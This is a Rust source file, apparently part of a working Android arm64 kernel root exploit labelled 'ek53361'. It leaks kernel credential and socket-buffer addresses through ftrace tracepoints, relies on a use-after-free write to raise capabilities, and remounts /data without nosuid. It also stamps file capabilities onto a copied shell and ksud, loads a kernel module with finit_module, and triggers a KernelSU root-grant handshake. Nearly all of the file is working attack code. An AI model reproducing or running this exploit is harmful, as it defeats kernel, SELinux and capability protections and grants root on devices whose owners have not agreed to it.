            147, /* setresuid */
            uid as c_long,
            uid as c_long,
            uid as c_long,
        )
    };
    println!(
        "[credleak] setresuid ret={r} errno={}",
        std::io::Error::last_os_error().raw_os_error().unwrap_or(0)
    );
    let mut found = None;
    for _ in 0..400 {
        let buf = read_cpu_raw(0, 512 * 1024);
        if buf.is_empty() {
            let ts = Timespec {
                sec: 0,
                nsec: 2_000_000,
            };
            unsafe {
                let _ = nanosleep(&ts, std::ptr::null_mut());
            }
            continue;
        }
        let mut evs = Vec::new();
        parse(&buf, evid, &mut evs);
        for x in evs.iter().filter(|x| x.pid == pid) {
            println!(
                "[credleak] cand site=0x{:x} ptr=0x{:x} req={} alloc={}",
                x.site, x.ptr, x.req, x.alloc
            );
            if cred_site_match(x.site, slide) && x.req == cred_req() {
                found = Some((x.ptr, x.site));
                break;
            }
        }
        if found.is_some() {
            break;
        }
    }
    let _ = disable_kmalloc();
    found
}

/// An exec'd child inherits every uhid carrier and socket fd opened by the
/// exploit.  The credential child only needs stdio; dropping the rest keeps
/// the post-root shell and ksud from inheriting thousands of exploit fds.
fn close_inherited_fds() {
    let mut fds = Vec::new();
    if let Ok(dir) = std::fs::read_dir("/proc/self/fd") {
        for ent in dir.flatten() {
            if let Some(n) = ent.file_name().to_str().and_then(|s| s.parse::<i32>().ok()) {
                if n > 2 {
                    fds.push(n);
                }
            }
        }
    }
    for fd in fds {
        unsafe {
            let _ = close(fd);
        }
    }
}

/// Pick a 4G-aligned linear-map boundary that two live slab allocations
/// bracket.  The single-field cred write stores `T-8` at F, so F must be
/// mapped writable, while securebits=0 needs F's low 32 bits to be zero.
/// Deriving F from the cred alone is unsafe: the 4G window base can fall
/// below the RAM bank (or on the read-only kernel-image alias) and the
/// store faults.  Two real kmalloc pointers on both sides of a boundary
/// are evidence that boundary is present RAM in the same bank.
fn pick_faddr(cands: &[u64]) -> Option<u64> {
    let mut best: Option<(u64, u64)> = None; // (score bytes, boundary)
    let mut bounds: Vec<u64> = cands.iter().map(|&p| p & !0xFFFF_FFFFu64).collect();
    bounds.sort_unstable();
    bounds.dedup();
    for &b in &bounds {
        // 39-bit arm64 kernel direct map starts at 0xffffff8000000000.
        if b < 0xFFFF_FF80_0000_0000u64 {
            continue;
        }
        let below = cands.iter().copied().filter(|&p| p < b).max();
        let above = cands.iter().copied().filter(|&p| p >= b).min();
        if let (Some(lo), Some(hi)) = (below, above) {
            let dl = b - lo;
            let dh = hi - b;
            if dl <= 0x1_0000_0000 && dh <= 0x1_0000_0000 {
                let score = dl.max(dh);
                if best.map_or(true, |(s, _)| score < s) {
                    best = Some((score, b));
                }
            }
        }
    }
    best.map(|(_, b)| b)
}

#[cfg(test)]
mod faddr_tests {
    use super::pick_faddr;

    #[test]
    fn picks_proven_g142_boundary() {
        // The 2026-11-26 21:03 panic run's credleak candidates.  The cred's
        // own window (0xffffff8000000000) is the RO kernel-image alias; the
        // bracketed choice is the page the earlier g142 runs already used.
        let cands = [
            0xffffff8034e8c000,
            0xffffff892e3eb600,
            0xffffff8809d9c300,
            0xffffff8924a12820,
            0xffffff8b7f70c310,
            0xffffff8b572dd1f8,
            0xffffff80367a0630,
            0xffffff8a0a232b60,
            0xffffff8924a13ba0,
            0xffffff8b7f70db90,
            0xffffff8b572ddc18,
            0xffffff80367a0990,
            0xffffff8a0a232968,
            0xffffff8b7bb95a00,
            0xffffff8a4fb25e00,
            0xffffff8af6f30900,
            0xffffff88317a1500,
            0xffffff8950f18f80,
            0xffffff8033d399c0,
        ];
        assert_eq!(pick_faddr(&cands), Some(0xffffff8b00000000));
    }

    #[test]
    fn rejects_low_window_without_lower_neighbour() {
        let cands = [0xffffff8033d399c0, 0xffffff80367a0630];
        assert_eq!(pick_faddr(&cands), None);
    }

    #[test]
    fn picks_contiguous_ram_boundary() {
        let cands = [0xffffff80fff00000, 0xffffff8100001000];
        assert_eq!(pick_faddr(&cands), Some(0xffffff8100000000));
    }
}

/// Leak a child's post-exec cred: fork, have the child exec this same
/// binary with "credchild" (execve always allocates a fresh cred through
/// prepare_creds), and capture that kmem_cache_alloc record for the child's
/// pid.  The child polls /data/local/tmp/credchild_go, then reports its uid.
/// The optional post-chain path travels in argv because both execs use an
/// empty envp (the environment, including EK53361_POST, is not inherited).
pub fn leak_cred_exec(slide: u64) -> Option<(i32, u64)> {
    pin_cpu(0);
    let evid = match std::fs::read_to_string("/sys/kernel/tracing/events/kmem/kmem_cache_alloc/id")
    {
        Ok(t) => match t.trim().parse::<u32>() {
            Ok(v) => v,
            Err(_) => return None,
        },
        Err(_) => return None,
    };
    if !enable_event("kmem_cache_alloc") {
        println!("[credleak] trigger write failed");
        return None;
    }
    for _ in 0..10 {
        let _ = read_cpu_raw(0, 64 * 1024);
    }
    let token = format!("{}", std::process::id());
    let tok = format!("{token}\0");
    let post = std::env::var("EK53361_POST").unwrap_or_default();
    let pid = unsafe { fork() };
    if pid == 0 {
        let path = b"/proc/self/exe\0";
        let a0 = b"ek53361\0";
        let a1 = b"credchild\0";
        let post_c = std::ffi::CString::new(post.as_str()).unwrap();
        let mut argv: Vec<*const u8> = vec![a0.as_ptr(), a1.as_ptr(), tok.as_ptr()];
        if !post.is_empty() {
            argv.push(post_c.as_ptr() as *const u8);
        }
        argv.push(std::ptr::null());
        unsafe {
            syscall(
                221, /* execve */
                path.as_ptr() as c_long,
                argv.as_ptr() as c_long,
                0 as c_long,
            );
            _exit(1);
        }
    }
    if pid < 0 {
        println!("[credleak] fork failed");
        let _ = disable_event("kmem_cache_alloc");
        return None;
    }
    println!("[credleak] exec child pid={pid}");
    let mut found: Option<(i32, u64)> = None;
    // Keep every slab pointer this child allocated: they are live direct-map
    // addresses of this boot and bracket a safe 4G-aligned write target.
    let mut cands: Vec<u64> = Vec::new();
    let mut grace = 0u32;
    for _ in 0..600 {
        let buf = read_cpu_raw(0, 512 * 1024);
        if buf.is_empty() {
            let ts = Timespec {
                sec: 0,
                nsec: 2_000_000,
            };
            unsafe {
                let _ = nanosleep(&ts, std::ptr::null_mut());
            }
            if found.is_some() {
                grace += 1;
                if grace >= 12 {
                    break;
                }
            }
            continue;
        }
        let mut evs = Vec::new();
        parse(&buf, evid, &mut evs);
        for x in evs.iter().filter(|x| x.pid == pid) {
            println!(
                "[credleak] cand site=0x{:x} ptr=0x{:x} req={} alloc={}",
                x.site, x.ptr, x.req, x.alloc
            );
            if !cands.contains(&x.ptr) {
                cands.push(x.ptr);
            }
            if found.is_none() && x.req == cred_req() && cred_site_match(x.site, slide) {
                found = Some((pid, x.ptr));
            }
        }
        if found.is_some() {
            // The cred usually appears early in the exec's allocation stream;
            // drain a short grace window so the candidate set covers the RAM
            // banks around it, not just the first few records.
            grace += 1;
            if grace >= 12 {
                break;
            }
            let ts = Timespec {
                sec: 0,
                nsec: 2_000_000,
            };
            unsafe {
                let _ = nanosleep(&ts, std::ptr::null_mut());
            }
            continue;
        }
    }
    if let Some((cpid, caddr)) = found {
        let faddr = pick_faddr(&cands).unwrap_or(0);
        if faddr != 0 {
            println!(
                "[credleak] bracketed F=0x{faddr:x} cands={}",
                cands.len()
            );
        } else {
            println!("[credleak] no bracketed F (cands={})", cands.len());
        }
        let _ = std::fs::write(
            "/data/local/tmp/credinfo",
            format!("{token} {cpid} {caddr:x} {faddr:x}\n"),
        );
    }
    let _ = disable_event("kmem_cache_alloc");
    found
}

/// Child side of the exec-based cred leak: wait for the parent's go marker,
/// then report uid/euid.
/// Zero-length iovec OOB recv.  iterate_and_advance2() clamps the copy
/// length to iter->count == 0 and returns before check_object_size, so the
/// kernel never dereferences skb->data, while trace_skb_copy_datagram_iovec
/// has already recorded the skb address at function entry.
/// Learn the MSG_OOB skb address while it is still a live queue entry.
/// The zero-length peek is trivially safe there (the skb has real fields),
/// so the dangling slot is never touched by a probe.
pub fn probe_live_oob(fd: c_int) -> u64 {
    ensure_tracing_on();
    let me = std::process::id() as i32;
    if !enable_sys("skb", "skb_copy_datagram_iovec") {
        println!("[oob] enable skb:skb_copy_datagram_iovec failed");
        return 0;
    }
    // Drain this CPU's backlog so only the fresh peek record can match.
    for _ in 0..64 {
        let b = read_cpu_raw(0, 1 << 20);
        if b.is_empty() {
            break;
        }
    }
    let _ = safe_oob_recv(fd, true);
    let mut s = 0u64;
    for _ in 0..8 {
        let b = read_cpu_raw(0, 1 << 20);
        if b.is_empty() {
            let ts = Timespec { sec: 0, nsec: 200_000 };
            unsafe { let _ = nanosleep(&ts, std::ptr::null_mut()); }
            continue;
        }
        let mut recs = Vec::new();
        parse_any(&b, 0, &mut recs);
        for r in &recs {
            // Shape match: the copy event carries our pid, the skb address
            // at p+8 and the OOB actor's chunk length (1) at p+16.  The
            // event id is kernel-specific, so do not require g142's 1059.
            if r.pid == me
                && r.req == 1
                && r.site != 0
                && (r.site >> 48) == 0xffff
            {
                s = r.site;
            }
        }
        if s != 0 {
            break;
        }
    }
    let _ = force_disable_sys("skb", "skb_copy_datagram_iovec");
    s
}

pub fn safe_oob_recv(fd: c_int, peek: bool) -> isize {
    let mut rb = [0u8; 1];
    let flags = MSG_OOB | MSG_DONTWAIT | if peek { MSG_PEEK } else { 0 };
    unsafe {
        recv(fd, rb.as_mut_ptr() as *mut c_void, 0, flags)
    }
}

/// Learn the dangling OOB skb address with the copy tracepoint; requires
/// skb:skb_copy_datagram_iovec to be enabled by the caller.
pub fn probe_oob_addr(fd: c_int) -> u64 {
    let me = std::process::id() as i32;
    let mut sink = Vec::new();
    read_all_cpus(&mut sink);
    let _ = safe_oob_recv(fd, true);
    let mut recs = Vec::new();
    read_all_cpus(&mut recs);
    let mut s = 0u64;
    for r in &recs {
        if r.pid == me && r.req == 1 && r.site != 0 && (r.site >> 48) == 0xffff {
            s = r.site;
        }
    }
    s
}

/// Validate the shell-only safe primitive on a live (non-UAF) socket:
/// the zero-length peek must not touch data, and the tracepoint must give
/// the skb address.
pub fn safetest() {
    ensure_tracing_on();
    let mut vp = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, vp.as_mut_ptr()) } != 0 {
        println!("[st] socketpair failed");
        return;
    }
    let me = std::process::id() as i32;
    let ob = b'X';
    let sr = unsafe { send(vp[1], &ob as *const u8 as *const c_void, 1, MSG_OOB) };
    println!("[st] send={sr} pid={me}");
    for it in 0..8 {
        let en = enable_sys("skb", "skb_copy_datagram_iovec");
        let mut sink = Vec::new();
        read_all_cpus(&mut sink);
        let pret = safe_oob_recv(vp[0], true);
        let mut raw_bytes = 0usize;
        let mut recs: Vec<RawRec> = Vec::new();
        let ncpu = std::thread::available_parallelism().map(|n| n.get()).unwrap_or(8);
        for cpu in 0..ncpu.min(16) {
            let buf = read_cpu_raw(cpu, 1 << 18);
            raw_bytes += buf.len();
            if !buf.is_empty() {
                parse_any(&buf, cpu, &mut recs);
            }
        }
        let n1059 = recs.iter().filter(|r| r.ev == EV_COPY_DGRAM).count();
        let nmine = recs.iter().filter(|r| r.ev == EV_COPY_DGRAM && r.pid == me).count();
        let _ = force_disable_sys("skb", "skb_copy_datagram_iovec");
        println!(
            "[st] it={it} en={en} peek={pret} raw={raw_bytes} ev1059={n1059} mine={nmine}"
        );
    }
    unsafe {
        let _ = close(vp[0]);
        let _ = close(vp[1]);
    }
}

/// Load a manager LKM from the root post child with its inherited
/// CAP_SYS_MODULE.  This is the 53361 chain's own KSU loader step; no other
/// CVE engine or agent mode is involved.
pub fn load_ko(path: &str, params: &str) {
    let c_path = std::ffi::CString::new(path).unwrap_or_default();
    let fd = unsafe {
        syscall(
            56, /* openat */
            (-100i64) as u64,
            c_path.as_ptr() as u64,
            0u64,
            0u64,
        )
    };
    if fd < 0 {
        let e = std::io::Error::last_os_error();
        println!("EK53361_LOADKO=open_fail rc={fd} err={e}");
        return;
    }
    let c_params = std::ffi::CString::new(params).unwrap_or_default();
    let rc = unsafe { syscall(273 /* finit_module */, fd as u64, c_params.as_ptr() as u64, 0u64) };
    let e = std::io::Error::last_os_error();
    unsafe {
        let _ = close(fd as c_int);
    }
    println!("EK53361_LOADKO=rc={rc} err={e}");
    if rc == 0 {
        grant_root();
    }
}

/// KernelSU GRANT_ROOT handshake, same magic reboot + ioctl 0x4b01 the
/// 99491 clean-room engine uses.  Without it the manager/shell userspace can
/// stay without uid-0 su even though the module is Live.
/// Relabel /data/adb/ksud as u:object_r:ksu_file:s0.  Without this the KSU
/// domain (and the manager) cannot execute the binary after enforcing is
/// restored, so the module looks Live but the manager never gets root.
pub fn relabel_ksu_file(path: &str) {
    let c_path = std::ffi::CString::new(path).unwrap_or_default();
    let name = std::ffi::CString::new("security.selinux").unwrap();
    let value = std::ffi::CString::new("u:object_r:ksu_file:s0").unwrap();
    let rc = unsafe {
        syscall(
            6, // __NR_lsetxattr (arm64 generic); path is the first argument
            c_path.as_ptr() as u64,
            name.as_ptr() as u64,
            value.as_ptr() as u64,
            (value.as_bytes().len() + 1) as u64,
            0u64,
        )
    };
    let e = std::io::Error::last_os_error();
    println!("EK53361_RELABEL=rc={rc} err={e}");
}

pub fn grant_root() {
    let mut fd: c_int = -1;
    let rc = unsafe {
        syscall(
            142, // __NR_reboot (arm64 generic)
            0xdeadbeefu32 as c_long,
            0xcafebabeu32 as c_long,
            0,
            &mut fd as *mut c_int as c_long,
        )
    };
    let err = std::io::Error::last_os_error();
    // Some KSU builds hand back the control fd while returning EINVAL, so
    // only fd matters (same rule as the reference ksu_grant_root()).
    if fd < 0 {
        println!("EK53361_GRANT_ROOT=fail fd rc={rc} err={err}");
        return;
    }
    let g = unsafe { syscall(29 /* ioctl */, fd as c_long, 0x4b01, 0, 0, 0) };
    let gerr = std::io::Error::last_os_error();
    unsafe {
        let _ = close(fd);
    }
    if g == 0 {
        println!("EK53361_GRANT_ROOT=ok");
    } else {
        println!("EK53361_GRANT_ROOT=fail ioctl rc={g} err={gerr}");
    }
}

const SH_CAP_PATH: &str = "/data/local/tmp/hb-sh-cap";

/// Give `path` file capabilities equal to the caller's permitted set.
///
/// The shell's securebits are 0x2f (NOROOT|NOROOT_LOCKED|NO_SETUID_FIXUP...)
/// and locked, so prctl cannot clear them.  A file with security.capability
/// and the effective flag keeps the capability set across exec regardless of
/// securebits; this replaces the 0x28 UAF write (and its 4G-aligned F page).
fn set_file_caps(path: &str) -> i64 {
    #[repr(C)]
    struct CapHdr {
        version: u32,
        pid: i32,
    }
    #[repr(C)]
    #[derive(Clone, Copy, Default)]
    struct CapData {
        effective: u32,
        permitted: u32,
        inheritable: u32,
    }
    let mut hdr = CapHdr { version: 0x2008_0522, pid: 0 };
    let mut data = [CapData::default(); 2];
    let r = unsafe {
        syscall(90 /* capget */, &mut hdr as *mut CapHdr as u64, data.as_mut_ptr() as u64)
    };
    if r != 0 {
        println!(
            "EK53361_FILECAP={path} capget_rc={r} err={}",
            std::io::Error::last_os_error()
        );
        return r;
    }
    #[repr(C)]
    struct VfsCap {
        magic: u32,
        p0: u32,
        i0: u32,
        p1: u32,
        i1: u32,
    }
    let v = VfsCap {
        // VFS_CAP_REVISION_2 | VFS_CAP_FLAGS_EFFECTIVE
        magic: 0x0200_0001,
        p0: data[0].permitted,
        i0: 0,
        p1: data[1].permitted,
        i1: 0,
    };
    let c_path = std::ffi::CString::new(path).unwrap_or_default();
    let c_name = std::ffi::CString::new("security.capability").unwrap();
    let rc = unsafe {
        syscall(
            6, /* lsetxattr */
            c_path.as_ptr() as u64,
            c_name.as_ptr() as u64,
            &v as *const VfsCap as u64,
            std::mem::size_of::<VfsCap>() as u64,
            0u64,
        )
    };
    println!(
        "EK53361_FILECAP={path} rc={rc} err={}",
        std::io::Error::last_os_error()
    );
    rc
}

/// Copy /system/bin/sh to a path we can tag with security.capability.
///
/// /data is mounted nosuid; the cred child remounts it without MS_NOSUID in
/// its private mount namespace before calling this, so the cap xattr on this
/// f2fs file is honored at exec.  A tmpfs is not usable: this kernel's tmpfs
/// returns EOPNOTSUPP for security.capability.
fn stage_capped_sh() -> bool {
    let dst = SH_CAP_PATH;
    if let Err(e) = std::fs::copy("/system/bin/sh", dst) {
        println!("EK53361_FILECAP={dst} copy_err={e}");
        return false;
    }
    use std::os::unix::fs::PermissionsExt;
    let _ = std::fs::set_permissions(dst, std::fs::Permissions::from_mode(0o755));
    set_file_caps(dst) == 0
}

pub fn exec_probe() {
    use std::io::Write;
    use std::os::unix::fs::PermissionsExt;
    let token = std::env::args().nth(2).unwrap_or_else(|| "0".to_string());
    let st = std::fs::read_to_string("/proc/self/status").unwrap_or_default();
    let mut lines = String::new();
    for l in st.lines() {
        if l.starts_with("Uid:") || l.starts_with("Gid:") || l.starts_with("CapPrm:")
            || l.starts_with("CapEff:") || l.starts_with("CapBnd:") || l.starts_with("NoNewPrivs:")
        {
            lines.push_str(l.trim());
            lines.push('\n');
        }
    }
    println!("[execprobe] after exec (uid={}):\n{}", unsafe { getuid() }, lines);
    let raise_rc = raise_effective();
    println!("[execprobe] capset_raise_rc={raise_rc}");
    let st2 = std::fs::read_to_string("/proc/self/status").unwrap_or_default();
    for l in st2.lines() {
        if l.starts_with("CapPrm:") || l.starts_with("CapEff:") {
            println!("[execprobe] after raise: {}", l.trim());
        }
    }
    let dir = format!("/data/local/tmp/rootmnt2_{token}");
    let _ = std::fs::create_dir_all(&dir);
    let c_src = std::ffi::CString::new("tmpfs").unwrap();
    let c_dir = std::ffi::CString::new(dir.clone()).unwrap();
    let c_typ = std::ffi::CString::new("tmpfs").unwrap();
    let c_opt = std::ffi::CString::new("size=64k").unwrap();
    let unshare_rc = unsafe { syscall(97 /* unshare */, 0x0002_0000u64) };
    let mount_rc = unsafe {
        syscall(40 /* mount */, c_src.as_ptr() as u64, c_dir.as_ptr() as u64,
                c_typ.as_ptr() as u64, 0u64, c_opt.as_ptr() as u64)
    };
    let mut file_ok = false;
    if mount_rc == 0 {
        file_ok = std::fs::write(format!("{dir}/proof.txt"), b"root-ok").is_ok();
        let _ = unsafe { syscall(39 /* umount2 */, c_dir.as_ptr() as u64, 0u64) };
    }
    // Real module load, if a prepared module is present; otherwise prove the
    // capability by reaching the ELF parser.
    let modpath = "/data/local/tmp/ek53361mod.ko";
    let mut mod_line;
    if std::path::Path::new(modpath).exists() {
        let c_path = std::ffi::CString::new(modpath).unwrap();
        let fd = unsafe {
            syscall(56 /* openat */, (-100i64) as u64, c_path.as_ptr() as u64, 0u64, 0u64)
        };
        if fd >= 0 {
            let rc = unsafe { syscall(273 /* finit_module */, fd as u64, b"\0".as_ptr() as u64, 0u64) };
            unsafe { let _ = syscall(57 /* close */, fd as u64); }
            mod_line = format!("finit_module rc={rc}");
            if rc == 0 {
                let c_name = std::ffi::CString::new("ek53361").unwrap();
                let drc = unsafe { syscall(106 /* delete_module */, c_name.as_ptr() as u64, 0u64) };
                mod_line.push_str(&format!(" loaded=1 UNLOADED=1 delete_rc={drc}"));
            }
        } else {
            mod_line = format!("open failed rc={fd}");
        }
    } else {
        mod_line = format!("no module file; finit_cap_probe={}", finit_cap_probe());
    }
    println!("[execprobe] unshare_rc={unshare_rc} mount_rc={mount_rc} file_ok={file_ok} {mod_line}");
    if let Ok(mut f) = std::fs::OpenOptions::new()
        .create(true).write(true).truncate(true).open(&format!("/data/local/tmp/execprobe_{token}.txt"))
    {
        let _ = writeln!(f, "unshare_rc={unshare_rc} mount_rc={mount_rc} file_ok={file_ok} {mod_line}");
        let _ = f.write_all(lines.as_bytes());
        let _ = f.sync_data();
    }
    // Optional post-root chain: the KSU userspace loader staged by the app
    // or harness.  We already hold uid 0 and the raised capability set, so
    // the same shell the final chain uses can run finit_module + ksud.
    // The path is carried in argv because the cred child was exec'd with an
    // empty environment; direct runs may still set EK53361_POST.
    let post = std::env::args()
        .nth(3)
        .filter(|s| !s.is_empty())
        .or_else(|| std::env::var("EK53361_POST").ok())
        .unwrap_or_default();
    if !post.is_empty() {
        // 9.462: the cred child closed every inherited fd, so nothing printed
        // from here on reached the caller - the app only ever saw a hung ksud
        // stage and a missing post.log.  Record every decision in a file the
        // chain cats back, and try each shell candidate instead of guessing.
        let diag = format!("/data/local/tmp/postexec_{token}.txt");
        let dlog = |msg: &str| {
            if let Ok(mut f) = std::fs::OpenOptions::new()
                .create(true)
                .append(true)
                .open(&diag)
            {
                let _ = writeln!(f, "{msg}");
                let _ = f.sync_data();
            }
        };
        let post_ok = std::path::Path::new(&post).exists();
        let post_mode = std::fs::metadata(&post).map(|m| m.permissions().mode()).unwrap_or(0);
        dlog(&format!(
            "post={post} uid={} exists={post_ok} mode={post_mode:o}",
            unsafe { getuid() }
        ));
        // 9.464: the exec'd shell keeps the raised caps only because it is a
        // file with security.capability.  Everything the shell then exec's
        // starts from an empty permitted set again, so ksud itself needs the
        // same tag: copy-free (the app pre-stages it) chmod + setxattr here,
        // while this process still holds CAP_SETFCAP.
        // 9.466: the manager renames its ksud to an arbitrary lib*.so, so the app
        // now stages the scored winner under the real name `ksud`.  Tag every
        // candidate we find, newest name first, so whichever the post script
        // execs keeps CAP_SYS_MODULE.
        let mut tagged = 0usize;
        for ksud in [
            "/data/local/tmp/ek53361/ksud",
            "/data/local/tmp/ek53361/libksud.so",
            "/data/adb/ksud",
        ] {
            if std::path::Path::new(ksud).exists() {
                let _ = std::fs::set_permissions(ksud, std::fs::Permissions::from_mode(0o755));
                let rc = set_file_caps(ksud);
                dlog(&format!("filecaps {ksud} rc={rc}"));
                tagged += 1;
            } else {
                dlog(&format!("filecaps {ksud} missing"));
            }
        }
        dlog(&format!("filecaps tagged={tagged}"));
        let mut cands: Vec<&str> = vec![SH_CAP_PATH];
        if SH_CAP_PATH != "/system/bin/sh" {
            cands.push("/system/bin/sh");
        }
        for cand in cands {
            if !std::path::Path::new(cand).exists() {
                dlog(&format!("sh {cand} missing"));
                continue;
            }
            let sh_mode = std::fs::metadata(cand).map(|m| m.permissions().mode()).unwrap_or(0);
            dlog(&format!("exec sh={cand} mode={sh_mode:o} script={post}"));
            let sh = std::ffi::CString::new(cand).unwrap();
            let a0 = std::ffi::CString::new("sh").unwrap();
            let a1 = std::ffi::CString::new(post.clone()).unwrap();
            let argv = [a0.as_ptr(), a1.as_ptr(), std::ptr::null()];
            unsafe {
                syscall(221 /* execve */, sh.as_ptr() as u64, argv.as_ptr() as u64, 0u64);
            }
            dlog(&format!(
                "execve {cand} failed err={}",
                std::io::Error::last_os_error()
            ));
        }
        dlog("no shell candidate left");
        println!("[execprobe] post exec failed");
    }
}

pub fn cred_child() {
    use std::io::Write;
    // The cred allocation we were exec'd for has already been captured by
    // the parent; drop the carriers/sockets inherited from the exploit now
    // so the post-root shell and ksud start with a clean fd table.
    close_inherited_fds();
    let token = std::env::args().nth(2).unwrap_or_else(|| "0".to_string());
    let post = std::env::args().nth(3).unwrap_or_default();
    let go = format!("/data/local/tmp/credchild_go_{token}");
    let fin = format!("/data/local/tmp/credchild_finish_{token}");
    let report = format!("/data/local/tmp/credchild_{token}.txt");
    let mut went = false;
    let mut waited = 0u64;
    while waited < 3_600_000 {
        if std::path::Path::new(&go).exists() {
            went = true;
            break;
        }
        let ts = Timespec { sec: 0, nsec: 100_000_000 };
        unsafe { let _ = nanosleep(&ts, std::ptr::null_mut()); }
        waited += 100;
    }
    if went {
        // Root proof: the chain wrote cap_permitted/cap_bset via the UAF
        // write; raising effective from permitted needs no capability.
        let raise_rc = raise_effective();
        println!("[credchild-proof] capset_raise_rc={raise_rc}");
        let setuid_rc = unsafe { syscall(146, 0u64) };
        let status = std::fs::read_to_string("/proc/self/status").unwrap_or_default();
        let mut cap_lines = String::new();
        for l in status.lines() {
            if l.starts_with("Uid:") || l.starts_with("CapEff:") || l.starts_with("CapPrm:") || l.starts_with("CapBnd:") {
                cap_lines.push_str(l.trim());
                cap_lines.push('\n');
            }
        }
        let dir = format!("/data/local/tmp/rootmnt_{token}");
        let _ = std::fs::create_dir_all(&dir);
        let c_src = std::ffi::CString::new("tmpfs").unwrap();
        let c_dir = std::ffi::CString::new(dir.clone()).unwrap();
        let c_typ = std::ffi::CString::new("tmpfs").unwrap();
        let c_opt = std::ffi::CString::new("size=64k").unwrap();
        let unshare_rc = unsafe { syscall(97 /* unshare */, 0x0002_0000u64 /* CLONE_NEWNS */) };
        let mount_rc = unsafe {
            syscall(40 /* mount */, c_src.as_ptr() as u64, c_dir.as_ptr() as u64,
                    c_typ.as_ptr() as u64, 0u64, c_opt.as_ptr() as u64)
        };
        let mut file_ok = false;
        if mount_rc == 0 {
            file_ok = std::fs::write(format!("{dir}/proof.txt"), b"root-ok").is_ok();
            let _ = unsafe { syscall(39 /* umount2 */, c_dir.as_ptr() as u64, 0u64) };
        }
        let u = unsafe { getuid() };
        if let Ok(mut f) = std::fs::OpenOptions::new()
            .create(true).write(true).truncate(true).open(&report)
        {
            let _ = writeln!(f, "uid={u} setuid_rc={setuid_rc} unshare_rc={unshare_rc} mount_rc={mount_rc} file_ok={file_ok}");
            let _ = f.write_all(cap_lines.as_bytes());
            let _ = f.sync_data();
        }
        println!("[credchild-proof] uid={u} setuid_rc={setuid_rc} unshare_rc={unshare_rc} mount_rc={mount_rc} file_ok={file_ok}");
        for l in cap_lines.lines() {
            println!("[credchild-proof] {l}");
        }
        let fprobe = finit_cap_probe();
        println!("[credchild-proof] finit_cap_probe={fprobe} (ENOEXEC/-8 => CAP_SYS_MODULE effective)");
        // Capability survival without the 0x28 securebits write: the shell's
        // securebits are 0x2f and locked, so give the engine binary and a
        // /system/bin/sh copy file capabilities.  exec applies them regardless
        // of securebits, keeping CAP_SYS_MODULE for the post's loadko and the
        // rest of the post shell's environment.
        // /data is nosuid, so file capabilities on /data are ignored at
        // exec.  The proof already unshared CLONE_NEWNS; make the mount tree
        // private (so the remount cannot propagate to the system namespace)
        // and remount /data without MS_NOSUID in this namespace only.
        let c_root = std::ffi::CString::new("/").unwrap();
        let prc = unsafe {
            syscall(40 /* mount */, 0u64, c_root.as_ptr() as u64, 0u64,
                    (0x4000u64 | 0x40000u64) /* MS_REC|MS_PRIVATE */, 0u64)
        };
        println!(
            "[credchild-proof] mnt_private rc={prc} err={}",
            std::io::Error::last_os_error()
        );
        let c_data = std::ffi::CString::new("/data").unwrap();
        let rrc = unsafe {
            syscall(40 /* mount */, 0u64, c_data.as_ptr() as u64, 0u64,
                    0x20u64 /* MS_REMOUNT */, 0u64)
        };
        println!(
            "[credchild-proof] data_remount rc={rrc} err={}",
            std::io::Error::last_os_error()
        );
        let self_path = std::fs::read_link("/proc/self/exe")
            .map(|p| p.to_string_lossy().into_owned())
            .unwrap_or_else(|_| "/data/local/tmp/ek53361".to_string());
        let engine_cap = set_file_caps(&self_path);
        let sh_ok = stage_capped_sh();
        println!(
            "[credchild-proof] filecaps engine_path={self_path} engine_rc={engine_cap} sh={SH_CAP_PATH} sh_ok={sh_ok} remount_rc={rrc}"
        );
        // Capability survival across exec: exec the direct file path (not
        // /proc/self/exe: the magic link ignored the file caps on g142 and
        // the probe saw CapPrm/CapEff=0).  The direct exec applies the
        // security.capability we just set on self_path.
        let c_path = std::ffi::CString::new(self_path.clone()).unwrap();
        let c_arg0 = std::ffi::CString::new("ek53361").unwrap();
        let c_arg1 = std::ffi::CString::new("execprobe").unwrap();
        let c_tok = std::ffi::CString::new(token.clone()).unwrap();
        let c_post = std::ffi::CString::new(post.clone()).unwrap();
        let mut argv: Vec<*const u8> =
            vec![c_arg0.as_ptr(), c_arg1.as_ptr(), c_tok.as_ptr()];
        if !post.is_empty() {
            argv.push(c_post.as_ptr() as *const u8);
        }
        argv.push(std::ptr::null());
        let envp = [std::ptr::null::<u8>()];
        unsafe {
            syscall(221 /* execve */, c_path.as_ptr() as u64,
                    argv.as_ptr() as u64, envp.as_ptr() as u64);
        }
        println!("[credchild-proof] execve failed");
        return;
    }
    let mut waited2 = 0u64;
    while waited2 < 3_600_000 {
        if std::path::Path::new(&fin).exists() {
            break;
        }
        let ts = Timespec { sec: 0, nsec: 100_000_000 };
        unsafe { let _ = nanosleep(&ts, std::ptr::null_mut()); }
        waited2 += 100;
    }
    let u = unsafe { getuid() };
    let e = unsafe { syscall(175 /* geteuid */) };
    let cap = std::fs::read_to_string("/proc/self/status")
        .ok()
        .and_then(|t| {
            t.lines()
                .find(|l| l.starts_with("CapEff:"))
                .map(|l| l.trim().to_string())
        })
        .unwrap_or_default();
    if let Ok(mut f) = std::fs::OpenOptions::new()
        .create(true)
        .write(true)
        .truncate(true)
        .open(&report)
    {
        let _ = writeln!(f, "uid={u} euid={e} {cap}");
        let _ = f.sync_data();
    }
    println!("[credchild] reported uid={u} euid={e} {cap}");
}
